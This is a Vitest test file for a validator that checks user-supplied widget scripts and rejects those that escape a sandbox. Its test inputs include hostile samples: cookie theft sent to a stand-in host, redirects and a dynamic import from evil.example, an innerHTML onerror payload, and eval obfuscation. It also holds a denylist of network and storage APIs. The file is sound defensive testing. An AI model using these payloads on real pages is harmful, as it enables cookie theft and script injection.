import { describe, expect, it } from 'vitest'
import { checkScript } from './script-check'

function messages(src: string): string[] {
  const r = checkScript(src)
  return r.ok ? [] : r.errors.map((e) => e.message)
}
const passes = (src: string) => expect(checkScript(src)).toEqual({ ok: true })
function rejects(src: string, message: string | RegExp) {
  const m = messages(src)
  expect(m.length, `expected an error for: ${src}`).toBeGreaterThan(0)
  expect(m.some((x) => (typeof message === 'string' ? x === message : message.test(x))), m.join(' | ')).toBe(true)
}

describe('safe scripts', () => {
  it('accepts US-2 scenario 1', () => {
    passes("root.classList.add('ready'); root.appendChild(document.createElement('span'))")
  })
  it('accepts an empty script', () => passes(''))
  it('accepts typical widget code', () => {
    passes(`
      const items = Array.from(root.querySelectorAll('li'))
      let i = 0
      function next() { i = (i + 1) % items.length; items.forEach((el, n) => el.classList.toggle('on', n === i)) }
      const t = setInterval(next, 1000)
      root.addEventListener('click', (e) => { e.preventDefault(); clearInterval(t) })
      const { length } = items
      for (const el of items) { el.dataset.n = String(length) }
      root.setAttribute('data-ready', 'yes')
      root.setAttribute('aria-label', 'x')
      root.toggleAttribute('id', true)
      root.removeAttribute('class')
      document.createTextNode('x'); document.createDocumentFragment()
      Object.keys({}); Object.freeze({})
      class A { m() { return 1 } static s = 2 }
      try { new A().m() } catch (err) { console.log(err) }
    `)
  })
  it('accepts a shadowed location (scenario 18)', () => {
    passes("const location = 1; root.dataset.n = String(location)")
    passes('function f(window) { return window.a } f({})')
    passes('let document = { createElement: 1 }; document.querySelector')
  })
  it('accepts computed access with a non-literal key (ADR 0015 residual, root[k])', () => {
    // Documented residual in ADR 0015: runtime-built keys are left to human review.
    passes("const k = 'x'; root[k] = 1; const o = {}; o[k]")
  })
  it('accepts createElement with an uppercase allowed tag literal', () => {
    passes("document.createElement('DIV')")
  })
})

describe('size and parse', () => {
  it('accepts exactly 20 KB and rejects 20 KB plus 1 byte', () => {
    const base = '/*'
    const pad = (n: number) => base + 'a'.repeat(n - 4) + '*/'
    passes(pad(20 * 1024))
    rejects(pad(20 * 1024 + 1), 'Script must be 20 KB or less')
  })
  it('counts bytes, not characters', () => {
    rejects('/*' + 'é'.repeat(10 * 1024) + '*/', 'Script must be 20 KB or less')
  })
  it('reports a syntax error with line and column', () => {
    const r = checkScript('var a = 1\nfunction (')
    expect(r.ok).toBe(false)
    if (!r.ok) {
      expect(r.errors[0].message).toMatch(/^Syntax error/)
      expect(r.errors[0].line).toBe(2)
      expect(r.errors[0].column).toBe(10)
    }
  })
  it('rejects a script that would close the wrapper', () => {
    rejects('}); x(); (function(){', /^Syntax error/)
  })
  it('rejects top-level return, import and export', () => {
    rejects('return 1', /^Syntax error/)
    rejects("import x from 'y'", /^Syntax error/)
  })
  it('enforces strict mode', () => {
    rejects('with (root) { a }', /^Syntax error/)
    rejects('var x = 010', /^Syntax error/)
  })
})

describe('forbidden text', () => {
  it('rejects </script in any case with position', () => {
    const r = checkScript("const s = '</script><img src=x>'")
    expect(r).toEqual({
      ok: false,
      errors: [{ message: 'The text </script is not allowed in scripts', line: 1, column: 12 }],
    })
    rejects("const s = '</SCRIPT>'", 'The text </script is not allowed in scripts')
  })
  it('rejects <!--', () => {
    rejects("const s = '<!--'", 'The text <!-- is not allowed in scripts')
  })
})

describe('this', () => {
  it.each([
    ['this.document', 'this.document.body.remove()'],
    ['this in a timer callback', "setTimeout(function () { this.location = 'https://evil.example' }, 0)"],
    ['this in a class method', 'class A { m() { return this.x } }'],
    ['this in an arrow at top level', 'const f = () => this'],
  ])('%s', (_n, src) => {
    rejects(src, 'this is not allowed; use root or a local variable')
  })
})

describe('free identifiers', () => {
  it('lists fetch and cookie (scenario 2)', () => {
    const m = messages("fetch('https://evil.example?c=' + document.cookie)")
    expect(m).toContain('fetch is not allowed')
    expect(m).toContain('cookie is not allowed')
  })
  it('rejects window (scenario 3)', () => {
    rejects("window['ev'+'al']('1')", 'window is not allowed')
  })
  it('rejects location (scenario 4)', () => {
    const m = messages("location.href = 'https://evil.example'")
    expect(m).toContain('location is not allowed')
  })
  it.each(['eval', 'Function', 'globalThis', 'self', 'top', 'XMLHttpRequest', 'WebSocket', 'localStorage', 'navigator'])(
    'rejects %s',
    (id) => rejects(`${id}`, `${id} is not allowed`),
  )
  it('rejects assignment to an undeclared identifier', () => {
    rejects('foo = 1', 'foo is not allowed')
  })
  it('does not let a block-scoped local leak out of its block', () => {
    rejects('{ let fetch = 1 } fetch(1)', 'fetch is not allowed')
  })
  it('treats hoisted var and function declarations as local', () => {
    passes('f(); function f() { var fetch = 1; return fetch }')
    passes('if (root) { var xhr = 1 } xhr')
  })
  it('treats params, catch params and destructured names as local', () => {
    passes('const f = ({ a, b: [c] }, ...rest) => a + c + rest.length; f({}, 1)')
    passes('try { root.a } catch ({ message }) { console.log(message) }')
  })
  it('does not treat property keys or labels as references', () => {
    passes('const o = { fetch: 1, XMLHttpRequest: 2 }; o.fetch; outer: for (;;) { break outer }')
  })
})

describe('document and Object allowlists', () => {
  it('rejects document.querySelector with a hint (scenario 5)', () => {
    rejects("document.querySelector('.other')", 'document.querySelector is not allowed; use root.querySelector')
  })
  it('rejects document.body and document.getElementById', () => {
    rejects('document.body', 'document.body is not allowed; use root.body')
    rejects("document['getElementById']('x')", 'document.getElementById is not allowed; use root.getElementById')
  })
  it('rejects document used as a value or with a runtime key', () => {
    rejects('const d = document', /document can only be used/)
    rejects('document[k]', /document can only be used/)
  })
  it('rejects Object members outside the allowlist', () => {
    rejects('Object.getPrototypeOf({})', 'Object.getPrototypeOf is not allowed')
    rejects('Object.defineProperty({}, "a", {})', 'Object.defineProperty is not allowed')
    rejects('const O = Object', /Object can only be used/)
  })
})

describe('denied member names', () => {
  const routes: [string, string][] = [
    ['root.ownerDocument.body.remove()', 'ownerDocument'],
    ['root.parentElement.nextElementSibling.remove()', 'nextElementSibling'],
    ['root.parentElement.nextElementSibling.remove()', 'parentElement'],
    ["root.closest('section').previousElementSibling.textContent = ''", 'closest'],
    ["root.closest('section').previousElementSibling.textContent = ''", 'previousElementSibling'],
    ['root.nextSibling', 'nextSibling'],
    ['root.previousSibling', 'previousSibling'],
    ['root.offsetParent', 'offsetParent'],
    ['root.parentNode', 'parentNode'],
    ["root.addEventListener('click', e => e.view.location = 'x')", 'view'],
    ["root.addEventListener('click', e => e.composedPath())", 'composedPath'],
    ["root.addEventListener('click', e => e.srcElement)", 'srcElement'],
    ["root.addEventListener('click', e => e.relatedTarget)", 'relatedTarget'],
    ["root.addEventListener('mouseout', e => e.toElement)", 'toElement'],
    ["root.addEventListener('mouseout', e => e.fromElement)", 'fromElement'],
    ['root.animate([], {})', 'animate'],
    ['root.getAnimations()', 'getAnimations'],
    ['root.ariaLabelledByElements[0]', 'ariaLabelledByElements'],
    ['root.ariaDescribedByElements', 'ariaDescribedByElements'],
    ['root.ariaControlsElements', 'ariaControlsElements'],
    ['root.ariaOwnsElements', 'ariaOwnsElements'],
    ['root.ariaFlowToElements', 'ariaFlowToElements'],
    ['root.ariaDetailsElements', 'ariaDetailsElements'],
    ['root.ariaErrorMessageElements', 'ariaErrorMessageElements'],
    ['root.ariaActiveDescendantElement', 'ariaActiveDescendantElement'],
    ["Object.assign(a, Object.fromEntries([['href', 'https://evil.example']]))", 'href is not allowed as an entry key'],
    ["Object.assign(a, Object.fromEntries([['style', 'position:fixed']]))", 'style is not allowed as an entry key; use classList'],
    ['root.querySelector("iframe").contentWindow', 'contentWindow'],
    ["root.querySelector('a').click()", 'click'],
    ["root.querySelector('a').href = 'https://evil.example'", 'href'],
    ["root.querySelector('img').src = 'x'", 'src'],
    ["root.style.position = 'fixed'", 'style is not allowed; use classList'],
    ["root.style.setProperty('position', 'fixed')", 'setProperty'],
    ["root.innerHTML = '<img src=x onerror=alert(1)>'", 'innerHTML'],
    ['root.popover', 'popover'],
    ['root.showModal()', 'showModal'],
    ['root.constructor', 'constructor'],
    ['root.__proto__', '__proto__'],
    ['navigator.sendBeacon', 'sendBeacon'],
    ['root.setAttributeNS(null, "a", "b")', 'setAttributeNS'],
    ['root.setAttributeNode(x)', 'setAttributeNode'],
  ]
  it.each(routes)('%s', (src, name) => {
    rejects(src, name.includes(' ') ? name : `${name} is not allowed`)
  })
  it("rejects literal computed access (root['innerHTML'])", () => {
    rejects("root['innerHTML'] = 'x'", 'innerHTML is not allowed')
    rejects('root[`innerHTML`] = "x"', 'innerHTML is not allowed')
  })
  it('rejects denied names through destructuring', () => {
    rejects('const { parentNode } = root', 'parentNode is not allowed as a key')
    rejects("const { ['style']: s } = root", 'style is not allowed as a key; use classList')
  })
  it('rejects denied names as object literal keys', () => {
    rejects("Object.assign(root, { innerHTML: '<b>x</b>' })", 'innerHTML is not allowed as a key')
    rejects("Object.assign(root.querySelector('a'), { href: 'https://evil.example' })", 'href is not allowed as a key')
    rejects("Object.assign(root, { ['innerHTML']: 'x' })", 'innerHTML is not allowed as a key')
    rejects("Object.assign(root, { 'innerHTML': 'x' })", 'innerHTML is not allowed as a key')
    rejects('const innerHTML = "x"; Object.assign(root, { innerHTML })', 'innerHTML is not allowed as a key')
  })
  it('accepts object literals with harmless keys', () => {
    passes('const o = { a: 1, ...{ b: 2 } }; Object.assign(root, o)')
  })
  it('rejects legacy accessors', () => {
    rejects("root.__lookupSetter__('innerHTML').call(root, 'x')", '__lookupSetter__ is not allowed')
    rejects("root.__lookupGetter__('parentNode').call(root)", '__lookupGetter__ is not allowed')
    rejects("root.__defineGetter__('a', () => 1)", '__defineGetter__ is not allowed')
    rejects("root.__defineSetter__('a', () => 1)", '__defineSetter__ is not allowed')
  })
  it('rejects attribute node routes', () => {
    rejects("root.querySelector('a').getAttributeNode('href').value = 'x'", 'getAttributeNode is not allowed')
    rejects("root.querySelector('a').attributes[0].value = 'x'", 'attributes is not allowed')
    rejects("root.getAttributeNodeNS(null, 'href')", 'getAttributeNodeNS is not allowed')
    rejects('root.attributes.setNamedItem(x)', 'setNamedItem is not allowed')
  })
  it('allows the implicit arguments binding in non-arrow functions only', () => {
    passes('function f() { return arguments.length }; f()')
    passes('const g = function () { return () => arguments[0] }; g()')
    rejects('const h = () => arguments.length', 'arguments is not allowed')
  })
  it('rejects denied names as class field and method keys', () => {
    rejects("class A { innerHTML = '<style>*{}</style>' }; Object.assign(root, new A())", 'innerHTML is not allowed as a key')
    rejects("class A { ['href'] = 'x' }; Object.assign(root, new A())", 'href is not allowed as a key')
    rejects('class A { open() {} }', 'open is not allowed as a key')
    passes('class A { label = 1 }; new A()')
  })
  it.each(['host', 'hostname', 'protocol', 'port', 'pathname', 'username', 'password', 'requestFullscreen', 'requestPointerLock'])(
    'rejects %s',
    (name) => {
      rejects(`root.querySelector('a').${name} = 'x'`, `${name} is not allowed`)
    },
  )
  it('rejects optional chaining access', () => {
    rejects('root?.parentNode', 'parentNode is not allowed')
  })
})

describe('createElement and attribute methods', () => {
  it("rejects createElement('iframe') and ('style')", () => {
    rejects("document.createElement('iframe')", 'createElement accepts only an allowed tag name as a literal')
    rejects("document.createElement('style')", 'createElement accepts only an allowed tag name as a literal')
  })
  it('rejects createElement with a non-literal tag', () => {
    rejects('document.createElement(tag)', 'createElement accepts only an allowed tag name as a literal')
    rejects("document.createElement('di' + 'v')", 'createElement accepts only an allowed tag name as a literal')
  })
  it("rejects setAttribute('onclick') and ('style')", () => {
    rejects("root.setAttribute('onclick', 'alert(1)')", "setAttribute('onclick') is not allowed")
    rejects("root.setAttribute('style', 'position:fixed')", "setAttribute('style') is not allowed")
    rejects("root.setAttribute('ONCLICK', 'x')", "setAttribute('ONCLICK') is not allowed")
    rejects("root.setAttribute('href', 'x')", "setAttribute('href') is not allowed")
  })
  it('rejects setAttribute with a non-literal name', () => {
    rejects("root.setAttribute(name, 'x')", 'setAttribute accepts only an allowed attribute name as a literal')
    rejects("root.setAttribute()", 'setAttribute accepts only an allowed attribute name as a literal')
  })
  it('checks toggleAttribute and removeAttribute too', () => {
    rejects("root.toggleAttribute('onclick')", "toggleAttribute('onclick') is not allowed")
    rejects('root.removeAttribute(n)', /removeAttribute accepts only/)
  })
  it('rejects aliasing the guarded methods', () => {
    rejects('const f = root.setAttribute', 'setAttribute can only be called directly')
    rejects("root.setAttribute.call(root, 'style', 'x')", 'setAttribute can only be called directly')
    rejects('const c = document.createElement', 'createElement can only be called directly')
  })
  it('rejects data- and aria- lookalikes that are not prefixes', () => {
    rejects("root.setAttribute('database', 'x')", "setAttribute('database') is not allowed")
  })
})

describe('entry keys and array literals', () => {
  it('rejects a denied entry key in new Map', () => {
    rejects("new Map([['href', x]])", 'href is not allowed as an entry key')
  })
  it('allows denied words elsewhere in an array literal', () => {
    passes("const a = ['a', 'href']; const b = ['open', 'closed']; const c = ['src', 'alt']")
    passes("['open', 'closed'].forEach(c => root.classList.remove(c))")
    passes("const modes = ['view', 'grid']")
  })
  it('names the key as the problem for object literals', () => {
    rejects("const o = { open: true }", 'open is not allowed as a key')
  })
})

describe('class private members', () => {
  it('accepts a private name that matches a denied name', () => {
    passes('class A { #open = 1 }')
  })
})

describe('import() and timers', () => {
  it('rejects dynamic import', () => {
    rejects("import('https://evil.example/x.js')", 'import() is not allowed')
  })
  it('rejects string timer arguments (scenario 7)', () => {
    rejects('setTimeout("alert(1)", 0)', 'setTimeout needs a function, not a string')
    rejects('setInterval(`x`, 1)', 'setInterval needs a function, not a string')
    rejects("setTimeout('a' + b, 1)", 'setTimeout needs a function, not a string')
  })
  it('accepts function timer arguments', () => {
    passes('setTimeout(() => root.classList.add("x"), 10); setTimeout(function () {}, 1)')
  })
})

describe('messages', () => {
  it('carries 1-based line and column', () => {
    const r = checkScript("root.a = 1\n  root.innerHTML = 'x'")
    expect(r).toEqual({
      ok: false,
      errors: [{ message: 'innerHTML is not allowed', line: 2, column: 8 }],
    })
  })
  it('lists multiple errors in source order without duplicates', () => {
    const r = checkScript('fetch(1)\nroot.parentNode')
    expect(r.ok).toBe(false)
    if (!r.ok) expect(r.errors.map((e) => e.message)).toEqual(['fetch is not allowed', 'parentNode is not allowed'])
  })
})
